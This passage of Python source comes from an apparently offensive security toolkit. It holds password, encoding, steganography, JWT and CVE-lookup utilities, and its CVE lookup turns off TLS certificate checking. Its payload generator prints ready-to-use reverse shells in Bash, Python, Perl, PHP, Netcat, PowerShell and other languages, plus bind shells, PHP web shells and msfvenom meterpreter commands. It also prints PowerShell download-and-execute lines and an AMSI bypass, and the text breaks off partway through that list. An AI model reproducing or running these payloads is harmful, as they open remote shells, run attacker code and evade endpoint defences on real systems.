            cpu = proc.get("CPU")
            cpu_str = f"{cpu:.1f}s" if cpu else "0"
            mem = proc.get("WorkingSet64", 0) or 0
            mem_mb = f"{mem // (1024*1024)}MB"
            path = proc.get("Path") or ""

            is_sus = name.lower() in suspicious_names or any(re.search(sp, path.lower()) for sp in suspicious_paths if path)
            color = C.RED if is_sus else C.WHITE
            print(f"  {color}{pid:<8}{C.RESET} {color}{name:<25}{C.RESET} {cpu_str:<10} {mem_mb:<12} {C.DIM}{path[:40]}{C.RESET}")

        # Suspicious analysis
        print(f"\n{C.BOLD}[2] Suspicious Process Analysis:{C.RESET}\n")
        found_sus = False
        for proc in processes:
            name = (proc.get("ProcessName") or "").lower()
            path = (proc.get("Path") or "").lower()
            pid = proc.get("Id", 0)

            reasons = []
            if name in suspicious_names:
                reasons.append("known malicious tool name")
            if path and any(re.search(sp, path) for sp in suspicious_paths):
                reasons.append("running from suspicious location")
            if not path and name not in ["idle", "system", "registry", "smss", "csrss", "wininit",
                                          "services", "lsass", "svchost", "fontdrvhost", "dwm",
                                          "memory compression", "secure system"]:
                reasons.append("no path (may be injected)")

            if reasons:
                found_sus = True
                print(f"  {C.RED}[!] PID {pid} ({name}): {', '.join(reasons)}{C.RESET}")
                if path:
                    print(f"      {C.DIM}Path: {path}{C.RESET}")

        if not found_sus:
            print(f"  {C.GREEN}[+] No obviously suspicious processes detected{C.RESET}")

        # Network connections by process
        print(f"\n{C.BOLD}[3] Processes with Network Connections:{C.RESET}\n")
        netstat = _run(["netstat", "-ano"], capture_output=True, text=True, timeout=15)
        pid_conns = {}
        for line in netstat.stdout.splitlines():
            if "ESTABLISHED" in line:
                parts = line.split()
                if len(parts) >= 5:
                    pid = parts[-1]
                    remote = parts[2]
                    pid_conns.setdefault(pid, []).append(remote)

        for pid, conns in sorted(pid_conns.items(), key=lambda x: len(x[1]), reverse=True)[:10]:
            proc_name = "?"
            for p in processes:
                if str(p.get("Id")) == pid:
                    proc_name = p.get("ProcessName", "?")
                    break
            print(f"  {C.WHITE}PID {pid} ({proc_name}): {len(conns)} connection(s){C.RESET}")
            for c in conns[:3]:
                print(f"    {C.DIM}-> {c}{C.RESET}")

    except Exception as e:
        print(f"{C.RED}[!] Error: {e}{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  NEW: CRYPTO & PASSWORDS TAB
# ═══════════════════════════════════════════════════════════════════

def password_strength():
    header("PASSWORD STRENGTH ANALYZER")
    pwd = input(f"{C.GREEN}[+] Password to analyze: {C.RESET}")
    if not pwd:
        return

    print(f"\n{C.BOLD}[1] Basic Analysis:{C.RESET}")
    length = len(pwd)
    has_upper = bool(re.search(r'[A-Z]', pwd))
    has_lower = bool(re.search(r'[a-z]', pwd))
    has_digit = bool(re.search(r'\d', pwd))
    has_special = bool(re.search(r'[^A-Za-z0-9]', pwd))
    unique_chars = len(set(pwd))

    print(f"  Length: {length}")
    print(f"  Uppercase: {'Yes' if has_upper else 'No'}")
    print(f"  Lowercase: {'Yes' if has_lower else 'No'}")
    print(f"  Digits: {'Yes' if has_digit else 'No'}")
    print(f"  Special: {'Yes' if has_special else 'No'}")
    print(f"  Unique chars: {unique_chars}")

    # Entropy
    charset_size = 0
    if has_upper: charset_size += 26
    if has_lower: charset_size += 26
    if has_digit: charset_size += 10
    if has_special: charset_size += 33
    entropy = length * math.log2(charset_size) if charset_size > 0 else 0

    print(f"\n{C.BOLD}[2] Entropy:{C.RESET}")
    print(f"  Charset size: {charset_size}")
    print(f"  Entropy: {entropy:.1f} bits")
    if entropy < 28:
        print(f"  {C.RED}[VERY WEAK] Crackable in seconds{C.RESET}")
    elif entropy < 36:
        print(f"  {C.RED}[WEAK] Crackable in minutes to hours{C.RESET}")
    elif entropy < 60:
        print(f"  {C.YELLOW}[MODERATE] Crackable in days to months{C.RESET}")
    elif entropy < 80:
        print(f"  {C.GREEN}[STRONG] Crackable in years{C.RESET}")
    else:
        print(f"  {C.GREEN}[VERY STRONG] Practically uncrackable{C.RESET}")

    # Pattern detection
    print(f"\n{C.BOLD}[3] Pattern Detection:{C.RESET}")
    common_patterns = [
        (r'(.)\1{2,}', "Repeated characters"),
        (r'(012|123|234|345|456|567|678|789|890)', "Sequential numbers"),
        (r'(abc|bcd|cde|def|efg|fgh|ghi|hij|ijk|jkl|klm|lmn|mno|nop|opq|pqr|qrs|rst|stu|tuv|uvw|vwx|wxy|xyz)', "Sequential letters"),
        (r'^[A-Z][a-z]+\d{1,4}$', "Name + number pattern"),
        (r'(qwerty|asdf|zxcv|1234|password|admin|letmein|welcome|monkey|dragon)', "Common password pattern"),
    ]
    found_patterns = False
    for pattern, desc in common_patterns:
        if re.search(pattern, pwd.lower()):
            print(f"  {C.RED}[!] {desc}{C.RESET}")
            found_patterns = True
    if not found_patterns:
        print(f"  {C.GREEN}[+] No common patterns detected{C.RESET}")

    # Crack time estimation
    print(f"\n{C.BOLD}[4] Crack Time Estimates:{C.RESET}")
    speeds = [
        ("Online attack (10/s)", 10),
        ("Offline slow hash (10K/s)", 10000),
        ("Offline fast hash (10B/s)", 10_000_000_000),
        ("GPU cluster (1T/s)", 1_000_000_000_000),
    ]
    combinations = charset_size ** length if charset_size > 0 else 1
    for name, speed in speeds:
        seconds = combinations / speed / 2  # average case
        if seconds < 60:
            time_str = f"{seconds:.1f} seconds"
        elif seconds < 3600:
            time_str = f"{seconds/60:.1f} minutes"
        elif seconds < 86400:
            time_str = f"{seconds/3600:.1f} hours"
        elif seconds < 86400 * 365:
            time_str = f"{seconds/86400:.1f} days"
        elif seconds < 86400 * 365 * 1000:
            time_str = f"{seconds/(86400*365):.1f} years"
        else:
            time_str = f"{seconds/(86400*365):.1e} years"
        print(f"  {name}: {time_str}")


def encryption_tool():
    header("ENCRYPTION / DECRYPTION TOOL")
    print(f"  {C.YELLOW}[1]{C.RESET} Base64 Encode/Decode")
    print(f"  {C.YELLOW}[2]{C.RESET} Hex Encode/Decode")
    print(f"  {C.YELLOW}[3]{C.RESET} ROT13 / ROT-N")
    print(f"  {C.YELLOW}[4]{C.RESET} XOR Encrypt/Decrypt")
    print(f"  {C.YELLOW}[5]{C.RESET} URL Encode/Decode")
    print(f"  {C.YELLOW}[6]{C.RESET} Binary Encode/Decode")
    print(f"  {C.YELLOW}[7]{C.RESET} Morse Code")
    print(f"  {C.YELLOW}[8]{C.RESET} Caesar Cipher Brute Force")
    print(f"  {C.YELLOW}[9]{C.RESET} Vigenere Cipher")

    choice = input(f"\n{C.GREEN}[?] Choice: {C.RESET}").strip()
    text = input(f"{C.GREEN}[+] Input text: {C.RESET}")
    if not text:
        return

    if choice == "1":
        try:
            decoded = base64.b64decode(text).decode(errors="ignore")
            print(f"\n  {C.CYAN}Decoded:{C.RESET} {decoded}")
        except Exception:
            pass
        encoded = base64.b64encode(text.encode()).decode()
        print(f"  {C.CYAN}Encoded:{C.RESET} {encoded}")

    elif choice == "2":
        try:
            decoded = bytes.fromhex(text.replace(" ", "")).decode(errors="ignore")
            print(f"\n  {C.CYAN}Decoded:{C.RESET} {decoded}")
        except Exception:
            pass
        encoded = text.encode().hex()
        print(f"  {C.CYAN}Encoded:{C.RESET} {encoded}")

    elif choice == "3":
        n = input(f"{C.GREEN}[+] Rotation (default 13): {C.RESET}").strip()
        n = int(n) if n.isdigit() else 13
        result = ""
        for c in text:
            if c.isalpha():
                base = ord('A') if c.isupper() else ord('a')
                result += chr((ord(c) - base + n) % 26 + base)
            else:
                result += c
        print(f"\n  {C.CYAN}Result:{C.RESET} {result}")

    elif choice == "4":
        key = input(f"{C.GREEN}[+] XOR key: {C.RESET}")
        if not key:
            print(f"{C.RED}[!] Key cannot be empty{C.RESET}")
            return
        result = ""
        for i, c in enumerate(text):
            result += chr(ord(c) ^ ord(key[i % len(key)]))
        print(f"\n  {C.CYAN}Result (hex):{C.RESET} {result.encode().hex()}")
        print(f"  {C.CYAN}Result (text):{C.RESET} {result}")

    elif choice == "5":
        decoded = urllib.parse.unquote(text)
        encoded = urllib.parse.quote(text)
        print(f"\n  {C.CYAN}Decoded:{C.RESET} {decoded}")
        print(f"  {C.CYAN}Encoded:{C.RESET} {encoded}")

    elif choice == "6":
        try:
            # Try decode
            bits = text.replace(" ", "")
            if all(c in "01" for c in bits):
                decoded = "".join(chr(int(bits[i:i+8], 2)) for i in range(0, len(bits), 8))
                print(f"\n  {C.CYAN}Decoded:{C.RESET} {decoded}")
        except Exception:
            pass
        encoded = " ".join(format(ord(c), '08b') for c in text)
        print(f"  {C.CYAN}Binary:{C.RESET} {encoded}")

    elif choice == "7":
        morse_map = {
            'A': '.-', 'B': '-...', 'C': '-.-.', 'D': '-..', 'E': '.', 'F': '..-.',
            'G': '--.', 'H': '....', 'I': '..', 'J': '.---', 'K': '-.-', 'L': '.-..',
            'M': '--', 'N': '-.', 'O': '---', 'P': '.--.', 'Q': '--.-', 'R': '.-.',
            'S': '...', 'T': '-', 'U': '..-', 'V': '...-', 'W': '.--', 'X': '-..-',
            'Y': '-.--', 'Z': '--..', '0': '-----', '1': '.----', '2': '..---',
            '3': '...--', '4': '....-', '5': '.....', '6': '-....', '7': '--...',
            '8': '---..', '9': '----.', ' ': '/',
        }
        reverse_morse = {v: k for k, v in morse_map.items()}
        if "." in text or "-" in text:
            decoded = "".join(reverse_morse.get(c, "?") for c in text.split(" "))
            print(f"\n  {C.CYAN}Decoded:{C.RESET} {decoded}")
        encoded = " ".join(morse_map.get(c.upper(), "?") for c in text)
        print(f"  {C.CYAN}Morse:{C.RESET} {encoded}")

    elif choice == "8":
        print(f"\n  {C.BOLD}Caesar Cipher Brute Force:{C.RESET}")
        for shift in range(1, 26):
            result = ""
            for c in text:
                if c.isalpha():
                    base = ord('A') if c.isupper() else ord('a')
                    result += chr((ord(c) - base - shift) % 26 + base)
                else:
                    result += c
            print(f"  {C.YELLOW}[ROT-{shift:02d}]{C.RESET} {result}")

    elif choice == "9":
        mode = input(f"{C.GREEN}[+] (e)ncrypt or (d)ecrypt: {C.RESET}").strip().lower()
        key = input(f"{C.GREEN}[+] Key: {C.RESET}").strip().upper()
        if not key or not key.isalpha():
            print(f"{C.RED}[!] Key must be alphabetic{C.RESET}")
            return
        result = ""
        ki = 0
        for c in text:
            if c.isalpha():
                base = ord('A') if c.isupper() else ord('a')
                shift = ord(key[ki % len(key)]) - ord('A')
                if mode == "d":
                    shift = -shift
                result += chr((ord(c) - base + shift) % 26 + base)
                ki += 1
            else:
                result += c
        print(f"\n  {C.CYAN}Result:{C.RESET} {result}")


def steganography_tool():
    header("STEGANOGRAPHY (LSB)")
    print(f"  {C.YELLOW}[1]{C.RESET} Hide text in BMP image")
    print(f"  {C.YELLOW}[2]{C.RESET} Extract text from BMP image")
    print(f"  {C.YELLOW}[3]{C.RESET} Analyze image for hidden data")

    choice = input(f"\n{C.GREEN}[?] Choice: {C.RESET}").strip()

    if choice == "1":
        img_path = input(f"{C.GREEN}[+] BMP image path: {C.RESET}").strip().strip('"')
        secret = input(f"{C.GREEN}[+] Secret text: {C.RESET}")
        if not os.path.isfile(img_path) or not secret:
            print(f"{C.RED}[!] Invalid input{C.RESET}")
            return
        try:
            with open(img_path, "rb") as f:
                data = bytearray(f.read())

            # BMP header is 54 bytes
            if data[:2] != b"BM":
                print(f"{C.RED}[!] Not a valid BMP file{C.RESET}")
                return

            # Encode message length + message
            msg = secret.encode()
            bits = format(len(msg), '032b') + ''.join(format(b, '08b') for b in msg)

            if len(bits) > len(data) - 54:
                print(f"{C.RED}[!] Message too long for this image{C.RESET}")
                return

            for i, bit in enumerate(bits):
                data[54 + i] = (data[54 + i] & 0xFE) | int(bit)

            out_path = img_path.rsplit(".", 1)[0] + "_steg.bmp"
            with open(out_path, "wb") as f:
                f.write(data)
            print(f"{C.GREEN}[+] Secret hidden in: {out_path}{C.RESET}")
        except Exception as e:
            print(f"{C.RED}[!] Error: {e}{C.RESET}")

    elif choice == "2":
        img_path = input(f"{C.GREEN}[+] BMP image path: {C.RESET}").strip().strip('"')
        if not os.path.isfile(img_path):
            print(f"{C.RED}[!] File not found{C.RESET}")
            return
        try:
            with open(img_path, "rb") as f:
                data = f.read()

            # Extract length (first 32 bits)
            if len(data) < 54 + 32:
                print(f"{C.RED}[!] File too small for steganography{C.RESET}")
                return
            length_bits = ""
            for i in range(32):
                length_bits += str(data[54 + i] & 1)
            msg_len = int(length_bits, 2)

            max_msg = (len(data) - 54 - 32) // 8
            if msg_len <= 0 or msg_len > max_msg or msg_len > 100000:
                print(f"{C.YELLOW}[-] No hidden message found (or corrupted){C.RESET}")
                return

            # Extract message
            msg_bits = ""
            for i in range(32, 32 + msg_len * 8):
                msg_bits += str(data[54 + i] & 1)

            msg = bytes(int(msg_bits[i:i+8], 2) for i in range(0, len(msg_bits), 8))
            print(f"\n{C.GREEN}[+] Hidden message:{C.RESET} {msg.decode(errors='ignore')}")
        except Exception as e:
            print(f"{C.RED}[!] Error: {e}{C.RESET}")

    elif choice == "3":
        img_path = input(f"{C.GREEN}[+] Image path: {C.RESET}").strip().strip('"')
        if not os.path.isfile(img_path):
            print(f"{C.RED}[!] File not found{C.RESET}")
            return
        try:
            with open(img_path, "rb") as f:
                data = f.read()

            size = len(data)
            print(f"\n{C.BOLD}  File Analysis:{C.RESET}")
            print(f"  Size: {size} bytes ({size/1024:.1f} KB)")
            print(f"  Magic bytes: {data[:4].hex()}")

            # Check for appended data after image
            if data[:2] == b"BM":
                bmp_size = struct.unpack_from("<I", data, 2)[0]
                if size > bmp_size:
                    extra = size - bmp_size
                    print(f"  {C.RED}[!] {extra} bytes appended after BMP data!{C.RESET}")
                    print(f"  {C.RED}    Hidden data likely present{C.RESET}")
                    preview = data[bmp_size:bmp_size+100]
                    print(f"  {C.DIM}    Preview: {preview[:50]}{C.RESET}")

            # Entropy check
            freq = [0] * 256
            for b in data:
                freq[b] += 1
            entropy = -sum((f/size) * math.log2(f/size) for f in freq if f > 0)
            print(f"  Entropy: {entropy:.4f} bits/byte")
            if entropy > 7.9:
                print(f"  {C.YELLOW}[!] Very high entropy - possible encrypted/compressed hidden data{C.RESET}")

            # LSB distribution
            lsb_ones = sum(1 for b in data[54:] if b & 1) if len(data) > 54 else 0
            lsb_total = max(len(data) - 54, 1)
            ratio = lsb_ones / lsb_total
            print(f"  LSB ratio: {ratio:.4f} (0.5 = normal, deviation may indicate steganography)")
            if abs(ratio - 0.5) < 0.01 and size > 10000:
                print(f"  {C.YELLOW}[!] LSB distribution suspiciously uniform - possible LSB steganography{C.RESET}")

        except Exception as e:
            print(f"{C.RED}[!] Error: {e}{C.RESET}")


def jwt_decoder():
    header("JWT DECODER")
    token = input(f"{C.GREEN}[+] JWT token: {C.RESET}").strip()
    if not token:
        return

    parts = token.split(".")
    if len(parts) != 3:
        print(f"{C.RED}[!] Invalid JWT format (expected 3 parts, got {len(parts)}){C.RESET}")
        return

    def b64_decode(s):
        s += "=" * (-len(s) % 4)
        return base64.urlsafe_b64decode(s)

    try:
        header_data = json.loads(b64_decode(parts[0]))
        payload = json.loads(b64_decode(parts[1]))
        signature = parts[2]

        print(f"\n{C.BOLD}[1] Header:{C.RESET}")
        for k, v in header_data.items():
            print(f"  {C.CYAN}{k}:{C.RESET} {v}")

        alg = header_data.get("alg", "")
        if alg.lower() == "none":
            print(f"  {C.RED}[!!!] Algorithm is 'none' - token has NO signature verification!{C.RESET}")
        elif alg.startswith("HS"):
            print(f"  {C.YELLOW}[*] HMAC algorithm - symmetric key (server secret){C.RESET}")
        elif alg.startswith("RS") or alg.startswith("ES"):
            print(f"  {C.GREEN}[*] Asymmetric algorithm - public/private key pair{C.RESET}")

        print(f"\n{C.BOLD}[2] Payload:{C.RESET}")
        for k, v in payload.items():
            display = v
            if k in ("exp", "iat", "nbf") and isinstance(v, (int, float)):
                try:
                    dt = datetime.fromtimestamp(v)
                    display = f"{v} ({dt.isoformat()})"
                    if k == "exp" and datetime.now().timestamp() > v:
                        display += f" {C.RED}[EXPIRED]{C.RESET}"
                    elif k == "exp":
                        remaining = v - datetime.now().timestamp()
                        display += f" {C.GREEN}[valid for {remaining/3600:.1f}h]{C.RESET}"
                except Exception:
                    pass
            print(f"  {C.CYAN}{k}:{C.RESET} {display}")

        print(f"\n{C.BOLD}[3] Signature:{C.RESET}")
        print(f"  {C.DIM}{signature[:50]}{'...' if len(signature)>50 else ''}{C.RESET}")

        # Security checks
        print(f"\n{C.BOLD}[4] Security Analysis:{C.RESET}")
        if alg.lower() == "none":
            print(f"  {C.RED}[CRITICAL] No algorithm - anyone can forge this token{C.RESET}")
        if "admin" in str(payload).lower() or "role" in payload:
            print(f"  {C.YELLOW}[INFO] Contains role/privilege claims - verify server-side{C.RESET}")
        if "sub" in payload:
            print(f"  {C.WHITE}[INFO] Subject: {payload['sub']}{C.RESET}")
        if "iss" in payload:
            print(f"  {C.WHITE}[INFO] Issuer: {payload['iss']}{C.RESET}")

    except Exception as e:
        print(f"{C.RED}[!] Error decoding JWT: {e}{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  NEW: EXPLOIT & VULN TAB
# ═══════════════════════════════════════════════════════════════════

def cve_search():
    header("CVE / VULNERABILITY SEARCH")
    print(f"  {C.YELLOW}[1]{C.RESET} Search by product/keyword")
    print(f"  {C.YELLOW}[2]{C.RESET} Lookup specific CVE ID")
    choice = input(f"\n{C.GREEN}[?] Choice: {C.RESET}").strip()

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    if choice == "1":
        keyword = input(f"{C.GREEN}[+] Product/keyword (e.g. apache 2.4): {C.RESET}").strip()
        if not keyword:
            return
        print(f"\n{C.CYAN}[*] Searching CVEs for '{keyword}'...{C.RESET}\n")
        found = False
        # Primary: NIST NVD API
        try:
            print(f"{C.DIM}  Querying NVD database (may take 10-30s)...{C.RESET}", flush=True)
            url = f"https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch={urllib.parse.quote(keyword)}&resultsPerPage=15"
            req = urllib.request.Request(url, headers={"User-Agent": "RedVeil/1.0"})
            resp = urllib.request.urlopen(req, timeout=45, context=ctx)
            nvd_data = json.loads(resp.read(2_000_000).decode())
            vulns = nvd_data.get("vulnerabilities", [])
            if vulns:
                found = True
                print(f"  {C.GREEN}[+] Found {nvd_data.get('totalResults', len(vulns))} results (showing {len(vulns)}):{C.RESET}\n")
                for v in vulns:
                    cve = v.get("cve", {})
                    cve_id = cve.get("id", "?")
                    descs = cve.get("descriptions", [])
                    desc = next((d["value"] for d in descs if d.get("lang") == "en"), "No description")
                    metrics = cve.get("metrics", {})
                    score = "?"
                    severity = ""
                    for version in ["cvssMetricV31", "cvssMetricV30", "cvssMetricV2"]:
                        for m in metrics.get(version, []):
                            score = m.get("cvssData", {}).get("baseScore", "?")
                            severity = m.get("cvssData", {}).get("baseSeverity", "")
                            break
                        if score != "?":
                            break
                    score_color = C.RED if isinstance(score, (int, float)) and score >= 7 else (C.YELLOW if isinstance(score, (int, float)) and score >= 4 else C.GREEN)
                    sev_str = f" {severity}" if severity else ""
                    print(f"  {C.BOLD}{cve_id}{C.RESET} {score_color}[CVSS: {score}{sev_str}]{C.RESET}")
                    print(f"    {C.DIM}{desc[:150]}{C.RESET}\n")
        except Exception as e:
            print(f"{C.YELLOW}[!] NVD API: {e}{C.RESET}")
        # Fallback: CVE.org API
        if not found:
            try:
                print(f"{C.CYAN}[*] Trying CVE.org API...{C.RESET}\n")
                url2 = f"https://cveawg.mitre.org/api/cve?cveId={urllib.parse.quote(keyword)}"
                req2 = urllib.request.Request(url2, headers={"User-Agent": "RedVeil/1.0"})
                resp2 = urllib.request.urlopen(req2, timeout=20, context=ctx)
                data2 = json.loads(resp2.read(2_000_000).decode())
                cve_id = data2.get("cveMetadata", {}).get("cveId", "?")
                if cve_id != "?":
                    found = True
                    containers = data2.get("containers", {}).get("cna", {})
                    descs = containers.get("descriptions", [])
                    desc = descs[0].get("value", "No description") if descs else "No description"
                    print(f"  {C.BOLD}{cve_id}{C.RESET}")
                    print(f"    {C.DIM}{desc[:200]}{C.RESET}\n")
            except Exception:
                pass
        if not found:
            print(f"{C.RED}[!] No results found for '{keyword}'{C.RESET}")
            print(f"{C.YELLOW}[*] Try manually: https://nvd.nist.gov/vuln/search?query={urllib.parse.quote(keyword)}{C.RESET}")

    elif choice == "2":
        cve_id = input(f"{C.GREEN}[+] CVE ID (e.g. CVE-2021-44228): {C.RESET}").strip().upper()
        if not cve_id:
            return
        print(f"\n{C.CYAN}[*] Looking up {cve_id}...{C.RESET}\n")
        try:
            url = f"https://services.nvd.nist.gov/rest/json/cves/2.0?cveId={cve_id}"
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            resp = urllib.request.urlopen(req, timeout=20, context=ctx)
            data = json.loads(resp.read(2_000_000).decode())
            vulns = data.get("vulnerabilities", [])
            if vulns:
                cve = vulns[0].get("cve", {})
                descs = cve.get("descriptions", [])
                desc = next((d["value"] for d in descs if d.get("lang") == "en"), "No description")
                published = cve.get("published", "?")
                modified = cve.get("lastModified", "?")

                print(f"  {C.BOLD}ID:{C.RESET} {cve.get('id')}")
                print(f"  {C.BOLD}Published:{C.RESET} {published}")
                print(f"  {C.BOLD}Modified:{C.RESET} {modified}")

                metrics = cve.get("metrics", {})
                for version in ["cvssMetricV31", "cvssMetricV30", "cvssMetricV2"]:
                    for m in metrics.get(version, []):
                        cvss = m.get("cvssData", {})
                        score = cvss.get("baseScore", "?")
                        severity = cvss.get("baseSeverity", "?")
                        vector = cvss.get("vectorString", "?")
                        score_color = C.RED if isinstance(score, (int, float)) and score >= 7 else C.YELLOW
                        print(f"  {C.BOLD}CVSS:{C.RESET} {score_color}{score} ({severity}){C.RESET}")
                        print(f"  {C.BOLD}Vector:{C.RESET} {vector}")
                        break

                print(f"\n  {C.BOLD}Description:{C.RESET}")
                # Word wrap
                words = desc.split()
                line = "  "
                for w in words:
                    if len(line) + len(w) > 78:
                        print(f"  {C.WHITE}{line}{C.RESET}")
                        line = "  "
                    line += w + " "
                if line.strip():
                    print(f"  {C.WHITE}{line}{C.RESET}")

                # References
                refs = cve.get("references", [])
                if refs:
                    print(f"\n  {C.BOLD}References:{C.RESET}")
                    for ref in refs[:10]:
                        print(f"    {C.DIM}{ref.get('url', '?')}{C.RESET}")
            else:
                print(f"{C.YELLOW}[-] CVE not found{C.RESET}")
        except Exception as e:
            print(f"{C.RED}[!] Error: {e}{C.RESET}")


def payload_generator():
    header("PAYLOAD GENERATOR")
    print(f"  {C.YELLOW}[1]{C.RESET} Reverse Shell")
    print(f"  {C.YELLOW}[2]{C.RESET} Bind Shell")
    print(f"  {C.YELLOW}[3]{C.RESET} Web Shell (PHP)")
    print(f"  {C.YELLOW}[4]{C.RESET} MSFVenom Commands")
    print(f"  {C.YELLOW}[5]{C.RESET} PowerShell Payloads")

    choice = input(f"\n{C.GREEN}[?] Choice: {C.RESET}").strip()

    if choice in ("1", "2"):
        ip = input(f"{C.GREEN}[+] {'LHOST' if choice=='1' else 'RHOST'} (IP): {C.RESET}").strip()
        port = input(f"{C.GREEN}[+] Port: {C.RESET}").strip()
        if not ip or not port:
            return

        if choice == "1":
            label = "REVERSE SHELLS"
            shells = [
                ("Bash", f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"),
                ("Bash (alt)", f"bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'"),
                ("Python", f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"),
                ("Perl", f"perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'"),
                ("PHP", f"php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"),
                ("Ruby", f"ruby -rsocket -e'f=TCPSocket.open(\"{ip}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'"),
                ("Netcat", f"nc -e /bin/sh {ip} {port}"),
                ("Netcat (no -e)", f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f"),
                ("PowerShell", f"powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}}\""),
                ("Lua", f"lua -e \"require('socket');require('os');t=socket.tcp();t:connect('{ip}','{port}');os.execute('/bin/sh -i <&3 >&3 2>&3');\""),
            ]
        else:
            label = "BIND SHELLS"
            shells = [
                ("Netcat", f"nc -lvnp {port} -e /bin/sh"),
                ("Python", f"python3 -c 'import socket,subprocess;s=socket.socket();s.bind((\"\",{port}));s.listen(1);c,a=s.accept();import os;os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"),
                ("Perl", f"perl -e 'use Socket;$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));setsockopt(S,SOL_SOCKET,SO_REUSEADDR,1);bind(S,sockaddr_in($p,INADDR_ANY));listen(S,SOMAXCONN);accept(C,S);open(STDIN,\">&C\");open(STDOUT,\">&C\");open(STDERR,\">&C\");exec(\"/bin/sh -i\");'"),
                ("PHP", f"php -r '$s=socket_create(AF_INET,SOCK_STREAM,0);socket_bind($s,\"0.0.0.0\",{port});socket_listen($s);$c=socket_accept($s);$p=proc_open(\"/bin/sh -i\",[0=>[\"socket\",$c],1=>[\"socket\",$c],2=>[\"socket\",$c]],$pipes);'"),
            ]

        print(f"\n{C.BOLD}  {label}:{C.RESET}\n")
        for name, cmd in shells:
            print(f"  {C.CYAN}[{name}]{C.RESET}")
            print(f"  {C.WHITE}{cmd}{C.RESET}\n")

    elif choice == "3":
        print(f"\n{C.BOLD}  WEB SHELLS:{C.RESET}\n")
        shells = [
            ("Simple CMD", "<?php echo '<pre>'.shell_exec($_GET['cmd']).'</pre>'; ?>"),
            ("System", "<?php system($_REQUEST['cmd']); ?>"),
            ("Passthru", "<?php passthru($_GET['cmd']); ?>"),
            ("Eval", "<?php eval($_POST['code']); ?>"),
            ("File Manager", "<?php if(isset($_GET['f'])){echo file_get_contents($_GET['f']);}if(isset($_POST['f'])&&isset($_POST['d'])){file_put_contents($_POST['f'],$_POST['d']);} ?>"),
        ]
        for name, code in shells:
            print(f"  {C.CYAN}[{name}]{C.RESET}")
            print(f"  {C.WHITE}{code}{C.RESET}\n")

    elif choice == "4":
        ip = input(f"{C.GREEN}[+] LHOST: {C.RESET}").strip()
        port = input(f"{C.GREEN}[+] LPORT: {C.RESET}").strip()
        if not ip or not port:
            return
        print(f"\n{C.BOLD}  MSFVENOM COMMANDS:{C.RESET}\n")
        cmds = [
            ("Windows EXE", f"msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -f exe -o shell.exe"),
            ("Linux ELF", f"msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -f elf -o shell.elf"),
            ("Python", f"msfvenom -p python/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -o shell.py"),
            ("PHP", f"msfvenom -p php/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -f raw -o shell.php"),
            ("JSP", f"msfvenom -p java/jsp_shell_reverse_tcp LHOST={ip} LPORT={port} -f raw -o shell.jsp"),
            ("ASP", f"msfvenom -p windows/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -f asp -o shell.asp"),
            ("WAR", f"msfvenom -p java/jsp_shell_reverse_tcp LHOST={ip} LPORT={port} -f war -o shell.war"),
            ("Android APK", f"msfvenom -p android/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -o shell.apk"),
            ("macOS", f"msfvenom -p osx/x64/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -f macho -o shell.macho"),
            ("DLL", f"msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -f dll -o shell.dll"),
        ]
        for name, cmd in cmds:
            print(f"  {C.CYAN}[{name}]{C.RESET}")
            print(f"  {C.WHITE}{cmd}{C.RESET}\n")

    elif choice == "5":
        ip = input(f"{C.GREEN}[+] LHOST: {C.RESET}").strip()
        port = input(f"{C.GREEN}[+] LPORT: {C.RESET}").strip()
        if not ip or not port:
            return
        print(f"\n{C.BOLD}  POWERSHELL PAYLOADS:{C.RESET}\n")
        ps_payloads = [
            ("Download & Execute", f"powershell -ep bypass -c \"IEX(New-Object Net.WebClient).DownloadString('http://{ip}:{port}/payload.ps1')\""),
            ("Encoded Command", f"powershell -enc <base64_encoded_command>"),
            ("AMSI Bypass + Shell", f"powershell -ep bypass -c \"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true); $c=New-Object Net.Sockets.TCPClient('{ip}',{port}); ...\""),
            ("File Download", f"powershell -c \"(New-Object Net.WebClient).DownloadFile('http://{ip}:{port}/file.exe','C:\\Temp\\file.exe')\""),
